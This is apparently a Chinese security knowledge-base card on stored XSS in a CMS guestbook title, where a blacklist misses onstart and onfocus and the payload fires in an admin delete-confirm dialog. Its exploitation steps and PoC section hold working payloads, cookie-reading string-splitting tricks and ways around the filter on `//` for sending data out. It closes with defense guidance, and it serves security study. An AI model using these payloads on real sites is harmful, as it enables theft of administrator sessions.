---
id: web-generic-xss-guestbook-title-marquee-onstart-blacklist-gap
title: 留言标题存储型 XSS：事件黑名单漏掉 onstart/onfocus，marquee onstart 载荷经后台删除确认弹窗触发窃取管理员 Cookie
type: scenario
domain: web
path: web/generic/xss
technique: guestbook-title-marquee-onstart-blacklist-bypass
tags:
- xss
- stored-xss
- blacklist-bypass
- event-handler
- marquee
- onstart
- onfocus
- php
- cms
- admin
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1206
  verified_at: '2026-12-14T02:35:33+08:00'
  notes: 已对照原文与15张截图核对：usafestr/safestring 黑名单漏掉 onstart/onfocus、标题字段未经过滤入库、ConfirmDel 确认弹窗 HTML 渲染触发与截图06-15一致；标题与结论已按原文将触发点精确到删除确认弹窗。
url: /docs/web/generic/xss/web-generic-xss-guestbook-title-marquee-onstart-blacklist-gap/
draft: false
kb_aliases:
- marquee onstart 绕过
- 事件黑名单绕过 XSS
- 留言标题存储型 XSS
- 后台删除确认弹窗 XSS
- onstart onfocus 事件绕过
---

## 一句话结论

CMS 的留言过滤是关键字黑名单（覆盖 `alert`、`onerror`、`onmouseover` 等常见事件/函数），但漏掉 `onstart`、`onfocus` 等冷门事件，且留言标题在提交路径中没有被完整过滤即入库；提交 `<marquee onstart=prompt(1)><marquee>` 后，标题原样入库并在后台留言列表按 HTML 渲染，管理员点击删除时标题又被拼进 `ConfirmDel(...)` 确认弹窗并作为 HTML 解析，`marquee` 元素创建即触发 `onstart`，低权限账户可借此在高权限管理员浏览器中执行任意 JS、窃取管理员 Cookie。

## 原理

- **黑名单思路的覆盖缺口**：`usafestr` 先做 SQL 字符替换，再调用 `safestring::filter_sql/filter_script/filter_escape`；`filter_str` 用 badstr 数组批量替换危险字符和常见关键字。这类"列举危险事件名"的黑名单天然追不上 HTML 事件全集：`onerror`、`onmouseover`、`alert` 被列入，`onstart`、`onfocus` 未被列入，模糊测试（提交一组关键字看回显保留情况）即可枚举出存活事件。
- **字段过滤不完整**：前台留言 `formadd` 只对 name/mobile/phone 等部分字段调 `usafestr`，标题字段未走同一过滤；后台 `customform_add` 只对 `catid` 做 `usafestr`（其余字段至多 `htmlspecialchars`），留言标题因此可原样入库。实际测试中标题以原始 `<marquee onstart=prompt(1)><marquee>` 形式存入并在后台列表原样显示。
- **触发点不在留言页而在后台**：后台留言列表把标题当 HTML 输出；"删除"链接的确认弹窗把标题拼进 `ConfirmDel(...)` 的提示文案并作为 HTML 渲染（弹窗文本里出现 payload）。`<marquee>` 元素被创建后 `onstart` 事件自动触发（无需用户交互），`prompt(1)` 弹出。
- **危害升级**：留言功能通常对前台用户/低权限账户开放，而查看/删除留言的是高权限管理员；存储型 XSS 因此形成"低权限写入 → 高权限执行"的越权执行链，可读取 `document.cookie`（本例 Cookie 含管理员用户名/角色/登录时间等字段）并外带。

## 触发条件

- 留言/表单类功能允许低权限用户提交内容，且标题等字段未做输出编码或白名单过滤；
- 过滤实现为事件/函数关键字黑名单，未覆盖 `onstart`、`onfocus` 等事件（也未覆盖字符串拼接绕过，如 `document['coo'+'kie']`）；
- 后台管理页面把用户内容按 HTML 渲染（列表单元格、确认弹窗 innerHTML、内联 onclick 字符串等）；
- 管理员会浏览留言列表或执行删除操作。

## 利用步骤

1. 提交普通留言，观察回显与过滤行为；用关键字探针（alert/onerror/onmouseover/onstart/onfocus/prompt）判断哪些被删除/替换。
2. 选择存活事件构造无需交互的 payload：`<marquee onstart=prompt(1)><marquee>`。
3. 在留言标题提交并存储，登录后台确认列表中原样渲染。
4. 管理员点击删除时确认弹窗触发；若要窃取会话，把 `prompt(1)` 换成读取 `document.cookie` 并经图片/跳转外带；字符串可拼接规避关键字过滤（如 `document['coo'+'kie']`）。
5. 注意外带 URL 中的 `//` 可能被过滤，可用 `http:/\x2f`、`location` 跳转或 base64 拼接等方式绕过；原文尝试的 `document[...]('scr'+'ipt')` 外带因 `//` 被过滤未成功，可作为边界参考。

## PoC

```
存储型（后台列表/删除确认触发）：
<marquee onstart=prompt(1)><marquee>

读取 Cookie：
<input onfocus=prompt(document[`coo`+`kie`])>

原文尝试但失败的外带（// 被过滤）：
<input onfocus=document.body.appendChild(document[`cr`+`eateElement`](`scr`+`ipt`)).src=http://127.0.0.1>
```

后台渲染形态（删除确认）：

```
onclick="javascript:ConfirmDel('infoid','admin.php?...','确定要删除该信息<marquee onstart=prompt(1)><marquee>吗？',delmodal);"
```

## 变体与关联

- 事件变体：`onstart`（marquee）之外，`onfocus` + `autofocus`、`onanimationstart`、`ontoggle`（details）等冷门事件均可替换，参见 `web-generic-xss-custom-tag-autofocus-onfocus-auto-trigger`、`web-generic-xss-custom-tag-tabindex-anchor-onfocus-bypass` 等卡。
- 上下文变体：同一条存储内容可能落在列表单元格（HTML 上下文）、确认弹窗（JS 字符串 + HTML 渲染）或内联事件属性中，需按上下文调整引号/括号；实体编码在属性或 innerHTML 二次解析时可能被解码（mXSS 风险）。
- 关联：与关键字黑名单绕过类卡（双写/大小写/实体编码）互补——本卡不靠变形关键字，而是靠"换一个黑名单没列的事件"。

## 检测与防御

- 输出编码优先：后台列表、弹窗、内联事件属性一律按上下文编码（HTML 实体、JS 转义），弹窗文本用 `textContent` 而非 innerHTML；
- 输入侧用白名单而非黑名单（留言标题仅允许常规字符/长度），富文本用 HTML 解析器 + 标签属性白名单；
- 管理员 Cookie 设置 HttpOnly + SameSite，后台启用 CSP 限制内联事件处理器；
- 安全测试时用关键字探针枚举存活事件，比逐个猜 payload 更高效。
